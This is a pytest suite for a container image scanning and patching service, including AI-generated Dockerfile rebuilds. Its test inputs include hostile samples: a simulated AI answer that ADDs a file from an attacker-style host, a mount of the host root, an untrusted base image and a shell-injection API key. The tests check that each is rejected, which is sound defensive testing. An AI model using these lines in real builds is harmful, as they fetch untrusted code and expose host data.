import json
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import app as cif  # noqa: E402

ORIGINAL_REGISTRY_TAGS = cif.registry_tags

FIXABLE = {"VulnerabilityID": "CVE-2026-0001", "PkgName": "openssl", "Severity": "HIGH",
           "InstalledVersion": "3.0.0-r0", "FixedVersion": "3.0.1-r0"}
NPM = [{"VulnerabilityID": f"CVE-2026-100{index}", "PkgName": "tar", "Severity": "HIGH", "InstalledVersion": "7.5.22",
        "FixedVersion": "8.0.0", "PkgPath": "usr/local/lib/node_modules/npm/node_modules/tar/package.json"} for index in range(2)]
UNFIXABLE = {"VulnerabilityID": "CVE-2026-0002", "PkgName": "busybox", "Severity": "HIGH",
             "InstalledVersion": "1.36.0-r0"}


class FakeDocker:
    """Stands in for the docker and trivy CLIs."""

    def __init__(self):
        self.ids = {}
        self.builds = 0
        self.commands = []
        self.block = threading.Event()
        self.block.set()

    def resolve(self, ref):
        return self.ids.get(ref, ref)

    def stream(self, job, *args, timeout=900, stdin=None, display=None):
        if job.cancelled:
            raise cif.Cancelled()
        self.commands.append(args)
        job.append("$ " + " ".join(args))
        if args[:2] == ("docker", "pull"):
            tag = args[2].rsplit(":", 1)[1]
            self.ids[args[2]] = "sha256:original" if tag in ("3.20", "latest") else f"sha256:upgrade-{tag}"
            self.block.wait(5)
            if job.cancelled:
                raise cif.Cancelled()
        elif args[:2] == ("docker", "build"):
            self.builds += 1
            base = Path(args[args.index("-f") + 1]).read_text().split()[1]
            dockerfile = Path(args[args.index("-f") + 1]).read_text()
            clean = self.resolve(base).startswith("sha256:upgrade")
            self.ids[args[args.index("-t") + 1]] = ("sha256:npm-updated" if "npm install -g" in dockerfile
                                                    else "sha256:clean" if clean or "node_modules/npm " in dockerfile
                                                    else f"sha256:patched{self.builds}")
        elif args[0] == "trivy" and "remote" in args:
            source = args[-1]
            rows = [] if "slim" in source else [FIXABLE] if "alpine" in source else [FIXABLE, UNFIXABLE]
            report = {"Metadata": {"OS": {"Family": "alpine", "Name": "3.20"}},
                      "Results": [{"Target": source, "Class": "os-pkgs", "Type": "alpine", "Vulnerabilities": rows}]}
            Path(args[args.index("--output") + 1]).write_text(json.dumps(report))
        elif args[0] == "trivy":
            image_id = self.resolve(args[-1])
            rows = [FIXABLE, UNFIXABLE] if image_id == "sha256:original" else [UNFIXABLE]
            if image_id == "sha256:upgrade-3.20.9":
                rows = [FIXABLE]
            if image_id == "sha256:clean" or "slim" in image_id:
                rows = []
            app_rows = NPM if image_id == "sha256:upgrade-26-alpine" else NPM[:1] if image_id == "sha256:npm-updated" else []
            if app_rows:
                rows = []
            report = {"Metadata": {"ImageID": image_id},
                      "Results": [{"Target": "img (alpine 3.20)", "Class": "os-pkgs", "Type": "alpine", "Vulnerabilities": rows},
                                  {"Target": "Node.js", "Class": "lang-pkgs", "Type": "node-pkg", "Vulnerabilities": app_rows}]}
            Path(args[args.index("--output") + 1]).write_text(json.dumps(report))
        elif args[:2] == ("docker", "run") and any(arg.endswith("false") for arg in args):
            raise RuntimeError("docker exited with code 1.")

    def capture(self, job, *args, timeout=120):
        self.commands.append(args)
        if args[:3] == ("docker", "image", "inspect"):
            if "{{.Config.User}}" in args:
                return ""
            if "{{json .Config}}" in args:
                return json.dumps({"Entrypoint": ["/docker-entrypoint.sh"], "Cmd": ["serve"]})
            if "{{json .RepoDigests}}" in args:
                return "[]"
            return self.resolve(args[-1])
        if args[:2] == ("docker", "tag"):
            self.ids[args[3]] = self.resolve(args[2])
        if args[:3] == ("docker", "context", "show"):
            return "default"
        return ""


@pytest.fixture
def client(tmp_path, monkeypatch):
    fake = FakeDocker()
    monkeypatch.setattr(cif, "DATA", tmp_path)
    monkeypatch.setattr(cif, "stream", fake.stream)
    monkeypatch.setattr(cif, "capture", fake.capture)
    monkeypatch.setattr(cif.subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0, "", ""))
    monkeypatch.setattr(cif, "registry_tags", lambda image, contains=None, pages=3: {})
    monkeypatch.setattr(cif.shutil, "which", lambda name: None)  # exercise the package-manager patcher
    with TestClient(cif.app, base_url="http://localhost") as test_client:
        test_client.fake = fake
        yield test_client
    cif.ACTIVE.clear()
    cif.LIVE.clear()


def wait(client, key):
    for _ in range(200):
        if key not in cif.ACTIVE:
            return client.get(f"/api/images/{key}").json()
        time.sleep(0.02)
    raise AssertionError("job did not finish")


def act(client, key, **body):
    response = client.post(f"/api/images/{key}/actions", json=body)
    assert response.status_code == 202, response.text
    return wait(client, key)


def imported(client):
    response = client.post("/api/images", json={"registry": "docker.io", "name": "alpine", "tag": "3.20"})
    assert response.status_code == 202, response.text
    return wait(client, response.json()["id"])


def test_full_workflow(client, monkeypatch):
    image = imported(client)
    key = image["id"]
    assert image["job"]["state"] == "succeeded"
    assert image["source"] == "docker.io/library/alpine:3.20"
    assert [v["number"] for v in image["versions"]] == [1]
    assert image["blockers"] == ["Scan the current version.", "Pass functional validation on the current version."]

    image = act(client, key, action="scan")
    assert image["scan"]["total"] == 2 and image["scan"]["counts"]["HIGH"] == 2
    assert "Fix vulnerabilities" in image["hint"] and image["blocking"] == ["findings", "validation"]

    image = act(client, key, action="patch")
    assert image["job"]["state"] == "succeeded", client.get(f"/api/jobs/{image['job']['id']}/logs").json()
    assert image["current_id"] == "sha256:patched1"
    assert image["baseline"]["total"] == 2 and image["scan"]["total"] == 1
    assert "apk upgrade --no-cache openssl" in image["versions"][1]["dockerfile"]
    assert image["dockerfile"] == "FROM cif-current\n", "auto-patch must not overwrite the operator's draft"

    # Remaining finding has no fix: the hint points to safer versions, and nothing can waive it.
    assert "Find safer versions" in image["hint"]
    monkeypatch.setitem(cif.POLICY, "fixable_only", True)
    image = client.get(f"/api/images/{key}").json()
    assert image["blockers"] == ["Pass functional validation on the current version."]

    image = act(client, key, action="validate", command="/bin/sh -c true")
    assert image["validation"]["state"] == "passed" and image["blockers"] == []
    listed = client.get("/api/images").json()[0]
    assert listed["blockers"] == [] and listed["version"] == 2 and "findings" not in json.dumps(listed)

    registry = client.post("/api/registries", json={"name": "Lab", "host": "registry.lab:5000", "kind": "OCI"}).json()
    image = act(client, key, action="publish", registry=registry["id"], name="lab/alpine", tag="3.20-patched")
    assert image["publications"][0]["destination"] == "registry.lab:5000/lab/alpine:3.20-patched"
    assert image["publications"][0]["version"] == 2


def test_rollback_and_version_removal(client):
    key = imported(client)["id"]
    act(client, key, action="scan")
    image = act(client, key, action="patch")
    first, second = image["versions"]
    assert client.delete(f"/api/images/{key}/versions/{second['id']}").status_code == 409  # current
    assert client.post(f"/api/images/{key}/versions/{first['id']}/activate").status_code == 200
    image = client.get(f"/api/images/{key}").json()
    assert image["current_id"] == "sha256:original" and image["scan"]["total"] == 2
    assert client.delete(f"/api/images/{key}/versions/{first['id']}").status_code == 409  # original
    assert client.delete(f"/api/images/{key}/versions/{second['id']}").status_code == 200
    assert len(client.get(f"/api/images/{key}").json()["versions"]) == 1


def test_build_on_selected_base_and_identical_result(client):
    key = imported(client)["id"]
    act(client, key, action="scan")
    original = client.get(f"/api/images/{key}").json()["versions"][0]
    image = act(client, key, action="build", dockerfile="FROM cif-current\nRUN true\n", base=original["id"])
    build = next(args for args in client.fake.commands if args[:2] == ("docker", "build"))
    dockerfile = Path(build[build.index("-f") + 1])
    assert image["current_id"] == "sha256:patched1" and image["dockerfile"].startswith("FROM cif-current")
    assert not dockerfile.exists()  # temporary context is cleaned up


def test_concurrency_cancel_and_delete(client):
    client.fake.block.clear()
    response = client.post("/api/images", json={"registry": "docker.io", "name": "busybox"})
    key = response.json()["id"]
    assert client.post(f"/api/images/{key}/actions", json={"action": "scan"}).status_code == 409
    assert client.delete(f"/api/images/{key}").status_code == 409
    # Other images and settings stay available while a job runs.
    other = client.post("/api/images", json={"registry": "docker.io", "name": "nginx"})
    assert other.status_code == 202
    assert client.get("/api/registries").status_code == 200
    assert client.post(f"/api/images/{key}/cancel").status_code == 200
    client.fake.block.set()
    image = wait(client, key)
    wait(client, other.json()["id"])
    assert image["job"]["state"] == "cancelled"
    logs = client.get(f"/api/jobs/{image['job']['id']}/logs").json()
    assert logs["lines"][-1] == "Cancelled." and logs["next"] == len(logs["lines"])
    assert client.get(f"/api/jobs/{image['job']['id']}/logs", params={"since": logs["next"]}).json()["lines"] == []
    assert client.delete(f"/api/images/{key}").status_code == 200
    assert client.get(f"/api/images/{key}").status_code == 404
    # A removed image can be imported again.
    assert client.post("/api/images", json={"registry": "docker.io", "name": "busybox"}).status_code == 202


def test_duplicate_and_validation_errors(client):
    imported(client)
    duplicate = client.post("/api/images", json={"registry": "docker.io", "name": "library/alpine", "tag": "3.20"})
    assert duplicate.status_code == 409
    assert client.post("/api/images", json={"registry": "quay.io", "name": "busybox"}).status_code == 422
    key = client.get("/api/images").json()[0]["id"]
    assert client.post(f"/api/images/{key}/actions", json={"action": "patch"}).status_code == 409
    assert client.post(f"/api/images/{key}/actions", json={"action": "validate", "command": "-x"}).status_code == 422
    assert client.post(f"/api/images/{key}/actions", json={"action": "publish", "registry": "x", "name": "a"}).status_code == 409


def test_failed_validation_blocks_and_no_risks_can_be_accepted(client):
    key = imported(client)["id"]
    act(client, key, action="scan")
    image = act(client, key, action="validate", command="/bin/false")
    assert image["job"]["state"] == "failed" and "Functional validation failed." in image["blockers"]
    assert client.post("/api/settings/exceptions", json={"cve_ids": ["CVE-2026-0001"]}).status_code in (404, 405)
    assert client.put("/api/settings", json={}).status_code in (404, 405)
    assert any("High findings" in reason for reason in client.get(f"/api/images/{key}").json()["blockers"])


def test_restart_marks_interrupted_jobs_and_migrates_old_records(tmp_path, monkeypatch):
    monkeypatch.setattr(cif, "DATA", tmp_path)
    monkeypatch.setattr(cif.subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0, "", ""))
    with TestClient(cif.app, base_url="http://localhost"):
        pass
    old = {"id": "legacy", "name": "debian", "tag": "latest", "registry": "docker.io",
           "source": "docker.io/library/debian:latest", "created": "2026-12-11T00:00:00+00:00",
           "original_id": "sha256:a", "current_id": "sha256:b", "dockerfile": "FROM cif-current\nRUN x\n",
           "baseline": {"image_id": "sha256:a", "at": "t", "findings": [{"cve": "C", "package": "p", "severity": "HIGH",
                                                                         "installed": "1", "fixed": "2", "target": "t", "type": "debian", "class": "os-pkgs"}]},
           "scan": {"image_id": "sha256:b", "at": "t", "findings": []},
           "validation": {"image_id": "sha256:b", "state": "passed", "at": "t", "command": "true"},
           "validation_by_image": {}, "publications": [],
           "job": {"id": "j1", "action": "scan", "state": "running", "started": "t", "finished": None, "logs": ["working"]}}
    cif.save("images", old)
    with TestClient(cif.app, base_url="http://localhost") as client:
        image = client.get("/api/images/legacy").json()
        assert [v["kind"] for v in image["versions"]] == ["import", "build"]
        assert image["current_version"] == image["versions"][1]["id"]
        assert image["baseline"]["total"] == 1 and image["scan"]["total"] == 0
        assert image["validation"]["state"] == "passed" and image["blockers"] == []
        assert image["job"]["state"] == "failed"
        assert client.get("/api/jobs/j1/logs").json()["lines"] == ["working", "Interrupted by server restart."]


def test_log_window_and_errors(client):
    job = cif.Job("x", "scan")
    for index in range(cif.LOG_LIMIT + 10):
        job.append(f"line {index}")
    window = job.logs(0)
    assert window["skipped"] == 10 and window["lines"][0] == "line 10" and window["next"] == cif.LOG_LIMIT + 10
    assert client.get("/api/jobs/missing/logs").status_code == 404
    assert client.post("/api/images", json={"registry": "docker.io", "name": "UPPER"}).status_code == 422
    assert client.post("/api/images", headers={"Origin": "http://evil.test"},
                       json={"registry": "docker.io", "name": "alpine"}).status_code == 403


def fix(client, key):
    image = act(client, key, action="fix")
    record = client.get(f"/api/jobs/{image['job']['id']}/logs").json()
    assert image["job"]["state"] == "succeeded", record["lines"]
    return image, {step["key"]: step for step in record["steps"]}, record["result"]


def test_fix_patches_and_smoke_tests(client):
    key = imported(client)["id"]
    image, steps, result = fix(client, key)
    assert [steps[k]["state"] for k in ("scan", "upgrade", "patch", "ai", "verify")] == ["done", "skipped", "done", "skipped", "done"]
    assert result["before_total"] == 2 and result["after_total"] == 1 and result["remaining"]["unfixable"] == 1
    assert image["current_id"] == "sha256:patched1" and image["fix"]["final_version"] == 2
    assert image["validation"]["state"] == "passed" and image["validation"]["auto"]
    assert "Entrypoint check" in image["validation"]["command"]
    assert image["blocking"] == ["findings"] and "Find safer versions" in image["hint"]
    smoke = [args for args in client.fake.commands if args[:2] == ("docker", "run")]
    assert smoke and all("/docker-entrypoint.sh" in args and "serve" in args for args in smoke)


def test_fix_upgrades_base_tag_then_patches(client, monkeypatch):
    monkeypatch.setattr(cif, "registry_tags", lambda image, contains=None, pages=3: {"3.20": "sha256:x", "3.20.9": "sha256:y", "4.0": "sha256:z", "3.20-rc": "sha256:w"})
    key = imported(client)["id"]
    image, steps, result = fix(client, key)
    pulled = [args[2] for args in client.fake.commands if args[:2] == ("docker", "pull")]
    assert "docker.io/library/alpine:3.20.9" in pulled and not any(tag.endswith((":4.0", ":3.20-rc")) for tag in pulled)
    assert steps["upgrade"]["state"] == "done" and "3.20.9" in steps["upgrade"]["detail"]
    kinds = [version["kind"] for version in image["versions"]]
    assert kinds == ["import", "upgrade", "patch"], kinds
    assert image["versions"][1]["source"] == "docker.io/library/alpine:3.20.9"
    assert result["after_total"] == 0 and result["ready"] is True and image["blockers"] == []


def test_fix_discards_changes_that_fail_validation(client):
    key = imported(client)["id"]
    act(client, key, action="scan")
    act(client, key, action="validate", command="/bin/false")
    image, steps, result = fix(client, key)
    assert image["current_id"] == "sha256:original" and len(image["versions"]) == 1
    assert steps["patch"]["state"] == "failed" and steps["verify"]["state"] == "failed"
    assert result["after_total"] == 2


def test_fix_rebuilds_with_a_gemini_dockerfile(client, monkeypatch):
    seen = []
    answers = iter([
        {"dockerfile": "FROM cif-current\nADD https://evil.example/x /x\n", "summary": "first"},
        {"dockerfile": "FROM cif-current\nUSER 0\nRUN exit 1 # make the build fail\n", "summary": "second"},
        {"dockerfile": "```dockerfile\nFROM cif-current\nUSER 0\nRUN apk del --no-cache busybox-extras \\\n    && rm -rf /var/cache/apk/*\nUSER 0\n```", "summary": "Removes busybox.", "changes": ["remove busybox"]},
    ])

    def rebuild(settings, context, attempts):
        seen.append((context, [dict(item) for item in attempts]))
        return next(answers)

    original, built = client.fake.stream, []

    def stream(job, *args, **kwargs):
        if args[:2] == ("docker", "build"):
            built.append(Path(args[args.index("-f") + 1]).read_text())
        if args[:2] == ("docker", "build") and "exit 1" in built[-1]:
            job.append("ERROR: process did not complete successfully")
            raise RuntimeError("docker exited with code 1.")
        original(job, *args, **kwargs)
        if args[:2] == ("docker", "build") and "busybox" in Path(args[args.index("-f") + 1]).read_text():
            client.fake.ids[args[args.index("-t") + 1]] = "sha256:clean"

    monkeypatch.setattr(cif, "stream", stream)
    monkeypatch.setattr(cif, "gemini_rebuild", rebuild)
    assert client.put("/api/ai", json={"key": "secret-key-1234"}).json()["ready"]
    assert client.get("/api/ai").json()["key_hint"] == "…1234" and "secret" not in client.get("/api/ai").text
    key = imported(client)["id"]
    image, steps, result = fix(client, key)
    assert steps["ai"]["state"] == "done" and result["after_total"] == 0 and result["ai_summary"] == "Removes busybox."
    context, _ = seen[0]
    assert context["config"]["Entrypoint"] == ["/docker-entrypoint.sh"] and context["remaining_findings"][0]["package"] == "busybox"
    _, history = seen[2]
    assert "ADD is not allowed" in history[0]["result"] and "build failed" in history[1]["result"]
    assert "ERROR: process did not complete" in history[1]["build_output_tail"]
    assert built and not any("evil.example" in text for text in built)
    assert image["versions"][-1]["kind"] == "ai" and "apk del" in image["dockerfile"] and image["blockers"] == []
    assert client.put("/api/ai", json={"key": "bad key; rm"}).status_code == 422


def test_rebuild_action_needs_gemini_and_runs_only_the_ai_step(client, monkeypatch):
    key = imported(client)["id"]
    act(client, key, action="scan")
    assert client.post(f"/api/images/{key}/actions", json={"action": "rebuild"}).status_code == 409
    client.put("/api/ai", json={"key": "secret-key-1234"})
    monkeypatch.setattr(cif, "gemini_rebuild", lambda settings, context, attempts: {"dockerfile": "FROM cif-current\nRUN true\n", "summary": "noop"})
    image = act(client, key, action="rebuild")
    steps = [step["key"] for step in client.get(f"/api/jobs/{image['job']['id']}/logs").json()["steps"]]
    assert steps == ["scan", "ai", "verify"]
    assert not any(args[0] == "copa" or (args[:2] == ("docker", "pull") and args[2] != "docker.io/library/alpine:3.20")
                   for args in client.fake.commands)


@pytest.mark.parametrize("dockerfile, error", [
    ("FROM alpine:3.20\nRUN true\n", "must build from cif-current"),
    ("# syntax=evil/frontend\nFROM cif-current\n", "parser directives"),
    ("FROM cif-current\nRUN --mount=type=bind,source=/,target=/h true\n", "--mount"),
    ("FROM cif-current\nCOPY secrets /x\n", "COPY must use --from"),
    ("FROM evil.example.com/x:1 AS b\nFROM cif-current\n", "not an allowed base image"),
    ("FROM node AS b\nFROM cif-current\n", "not an allowed base image"),
    ("FROM cif-current\nVOLUME /x\n", "VOLUME is not allowed"),
])
def test_gemini_dockerfiles_are_restricted(dockerfile, error):
    with pytest.raises(RuntimeError, match=error):
        cif.ai_dockerfile(dockerfile)


def test_gemini_multistage_dockerfile_is_allowed():
    text = "FROM cif-current AS app\nFROM docker.io/library/node:26-alpine\nCOPY --from=app /app /app\nCOPY --from=cif-current /etc/x /etc/x\nUSER node\n"
    assert cif.ai_dockerfile(text) == text


def test_newer_tag_scopes():
    tags = ["3.19.0", "3.19.9", "3.19", "3.20.3", "4.0.1", "3.19.9-rc1", "v3.19.12", "edge"]
    assert cif.newer_tags("3.19.0", tags) == ["3.19.9"]
    assert cif.newer_tags("3.19.0", tags, "minor") == ["3.20.3", "3.19.9"]
    assert cif.newer_tags("3.19.0", tags, "major") == ["4.0.1", "3.20.3", "3.19.9"]
    assert cif.newer_tags("17-alpine", ["17.6-alpine", "18-alpine", "17.6", "17.2-alpine"]) == ["17.6-alpine", "17.2-alpine"]
    assert cif.newer_tags("latest", tags) == []


def test_tag_filter():
    assert cif.tag_filter("1.25.0-alpine", "patch") == "1.25."
    assert cif.tag_filter("17-alpine", "patch") == "17."
    assert cif.tag_filter("v2.3.1", "minor") == "v2."
    assert cif.tag_filter("3.19.0", "major") is None and cif.tag_filter("latest", "patch") is None


def test_google_integration_needs_only_a_key(client, monkeypatch):
    sent = []

    def request(path, key, body=None, timeout=90):
        sent.append((path, key))
        if key == "wrong":
            raise RuntimeError("Gemini returned 400: API key not valid.")
        return {"candidates": [{"content": {"parts": [{"text": "OK"}]}}]}

    monkeypatch.setattr(cif, "gemini_request", request)
    assert client.get("/api/ai").json() == {"connected": False, "model": "gemini-3.1-flash-lite", "from_env": False, "key_hint": None, "ready": False}
    assert client.post("/api/ai/test", json={}).status_code == 422
    failed = client.post("/api/ai/test", json={"key": "wrong"})
    assert failed.status_code == 502 and "not valid" in failed.json()["detail"]
    tested = client.post("/api/ai/test", json={"key": "good-key-9876"}).json()
    assert tested["ok"] and tested["model"] == "gemini-3.1-flash-lite"
    assert sent[-1] == ("models/gemini-3.1-flash-lite:generateContent", "good-key-9876")
    assert client.put("/api/ai", json={"key": "good-key-9876"}).json()["key_hint"] == "…9876"
    assert client.post("/api/ai/test", json={}).json()["ok"] and sent[-1][1] == "good-key-9876"
    assert client.put("/api/ai", json={"key": ""}).json()["connected"] is False

def test_suggest_safer_versions_and_switch(client, monkeypatch):
    tags = {"3.20.9": "d1", "3.20.9-slim": "d2", "3.20.9-bookworm-slim": "d2", "3.21.0-alpine": "d3", "3.21.0-rc1": "d4", "4.0.1-slim": "d5",
            "3.20.9-windowsservercore": "d6", "3.20": "d7"}
    monkeypatch.setattr(cif, "registry_tags", lambda image, contains=None, pages=3: tags)
    monkeypatch.setattr(cif, "hub_size", lambda image, tag, arch: 1000)
    key = imported(client)["id"]
    image = act(client, key, action="suggest")
    assert image["job"]["state"] == "succeeded", client.get(f"/api/jobs/{image['job']['id']}/logs").json()["lines"]
    found = image["alternatives"]
    assert [option["tag"] for option in found["options"]] == ["3.20.9-slim", "3.21.0-alpine", "3.20.9"]
    assert found["recommended"] == "3.20.9-slim" and found["current"]["total"] == 2
    assert found["options"][0]["meets_policy"] and found["options"][0]["family"] == "slim"
    assert len(image["versions"]) == 1, "suggesting must not change the image"
    steps = client.get(f"/api/jobs/{image['job']['id']}/logs").json()["steps"]
    assert [step["state"] for step in steps] == ["done", "done", "done", "done"]

    image = act(client, key, action="switch", tag="3.20.9-slim")
    assert image["job"]["state"] == "succeeded"
    assert image["versions"][-1]["kind"] == "switch" and image["versions"][-1]["source"].endswith(":3.20.9-slim")
    assert image["base_tag"] == "3.20.9-slim" and image["validation"]["state"] == "passed"
    assert client.post(f"/api/images/{key}/actions", json={"action": "switch", "tag": "3.20.9-slim"}).status_code == 409

    act(client, key, action="validate", command="/bin/false")
    image = act(client, key, action="switch", tag="3.21.0-alpine")
    assert image["job"]["state"] == "failed" and image["base_tag"] == "3.20.9-slim"
    assert [version["kind"] for version in image["versions"]] == ["import", "switch"]


def test_fix_switches_to_a_cleaner_variant(client, monkeypatch):
    tags = {"3.20.9-slim": "d2", "3.21.0-alpine": "d3"}
    monkeypatch.setattr(cif, "registry_tags", lambda image, contains=None, pages=3: tags)
    monkeypatch.setattr(cif, "hub_size", lambda image, tag, arch: 1000)
    key = imported(client)["id"]
    image, steps, result = fix(client, key)
    assert steps["variants"]["state"] == "done" and "3.20.9-slim" in steps["variants"]["detail"], {k: (v["state"], v["detail"]) for k, v in steps.items()}
    assert image["base_tag"] == "3.20.9-slim" and result["after_total"] == 0 and image["blockers"] == []
    assert any("cleaner variant" in note for note in result["notes"])
    assert image["alternatives"]["options"][0]["tag"] == "3.20.9-slim", "the search is shared with Safer versions"
    remote = len([args for args in client.fake.commands if args[0] == "trivy" and "remote" in args])
    act(client, key, action="validate", command="/bin/true")
    fix(client, key)
    assert len([args for args in client.fake.commands if args[0] == "trivy" and "remote" in args]) == remote, "nothing left: no new search"


def test_fix_keeps_the_variant_only_if_it_works(client, monkeypatch):
    monkeypatch.setattr(cif, "registry_tags", lambda image, contains=None, pages=3: {"3.20.9-slim": "d2"})
    monkeypatch.setattr(cif, "hub_size", lambda image, tag, arch: 1000)
    key = imported(client)["id"]
    act(client, key, action="validate", command="/bin/false")
    image = act(client, key, action="fix")
    steps = {step["key"]: step for step in client.get(f"/api/jobs/{image['job']['id']}/logs").json()["steps"]}
    assert steps["variants"]["state"] == "skipped" and image["base_tag"] == "3.20"
    assert all(version["kind"] != "switch" for version in image["versions"])


def test_app_line_from_environment(client, monkeypatch):
    key = imported(client)["id"]
    image = cif.get("images", key)
    image["source"], image["tag"] = "docker.io/library/node:latest", "latest"
    image["versions"][0]["source"] = image["source"]
    monkeypatch.setattr(cif, "capture", lambda job, *args, **kw: json.dumps({"Env": ["PATH=/bin", "NODE_VERSION=26.15.0"]}))
    assert cif.app_line(cif.Job(key, "suggest"), image, image["versions"][0]) == (26, 15, 0)
    published = ["26.15.0-alpine3.25", "26.15.0-alpine3.23", "26.15.0", "26.15.0-slim", "26.15.0-trixie-slim",
                 "27.0.0-alpha.0.3.0-alpine3.25", "26.14.0-alpine3.25", "26-alpine", "25.9.0-slim"]
    assert cif.alternative_tags(image, (26, 15, 0), "patch", published) == [
        "26.15.0-alpine3.25", "26.15.0-alpine3.23", "26.15.0-slim", "26.15.0-trixie-slim", "26.15.0"]


def test_fix_updates_then_removes_vulnerable_npm(client):
    response = client.post("/api/images", json={"registry": "docker.io", "name": "node", "tag": "26-alpine"})
    key = wait(client, response.json()["id"])["id"]
    image = act(client, key, action="scan")
    assert image["fixable_now"] == 2 and "Fix vulnerabilities" in image["hint"]
    image, steps, result = fix(client, key)
    assert steps["harden"]["state"] == "done", steps["harden"]
    assert [version["kind"] for version in image["versions"]] == ["import", "harden", "harden"]
    assert "npm install -g" in image["versions"][1]["dockerfile"] and "rm -rf /usr/local/lib/node_modules/npm" in image["versions"][2]["dockerfile"]
    assert result["after_total"] == 0 and image["validation"]["state"] == "passed"
    assert any("removed npm" in note for note in result["notes"])


def test_harden_can_be_turned_off(client, monkeypatch):
    monkeypatch.setitem(cif.POLICY, "harden", False)
    response = client.post("/api/images", json={"registry": "docker.io", "name": "node", "tag": "26-alpine"})
    key = wait(client, response.json()["id"])["id"]
    image, steps, result = fix(client, key)
    assert steps["harden"]["state"] == "skipped" and result["after_total"] == 2 and image["fixable_now"] == 0


def test_import_from_other_public_registries(client, monkeypatch):
    hosts = {item["host"] for item in client.get("/api/sources").json()}
    assert {"docker.io", "ghcr.io", "quay.io", "icr.io", "us.icr.io"} <= hosts
    image = wait(client, client.post("/api/images", json={"registry": "ghcr.io", "name": "linuxserver/nginx", "tag": "1.28.0"}).json()["id"])
    assert image["source"] == "ghcr.io/linuxserver/nginx:1.28.0" and image["job"]["state"] == "succeeded"
    missing = client.post("/api/images", json={"registry": "us.icr.io", "name": "mq", "tag": "latest"})
    assert missing.status_code == 422 and "namespace" in missing.json()["detail"]
    assert client.post("/api/images", json={"registry": "evil.example.com", "name": "a/b"}).status_code == 422
    monkeypatch.setattr(cif, "v2_tags", lambda registry, name, contains=None: {"1.28.1": None} if registry == "ghcr.io" else {})
    monkeypatch.setattr(cif, "registry_tags", ORIGINAL_REGISTRY_TAGS)
    assert cif.registry_tags(cif.get("images", image["id"]), "1.28") == {"1.28.1": None}


def test_ibm_cloud_registry_as_publish_destination(client):
    assert client.post("/api/registries", json={"name": "IBM", "host": "registry.example.com", "kind": "ICR"}).status_code == 422
    record = client.post("/api/registries", json={"name": "IBM Dallas", "host": "us.icr.io", "kind": "ICR", "username": "ignored"}).json()
    assert record["username"] == "iamapikey" and record["host"] == "us.icr.io"
    key = imported(client)["id"]
    act(client, key, action="scan")
    response = client.post(f"/api/images/{key}/actions", json={"action": "publish", "registry": record["id"], "name": "alpine", "password": "k"})
    assert response.status_code == 409  # blocked by the rules first; ICR naming is checked once publishable
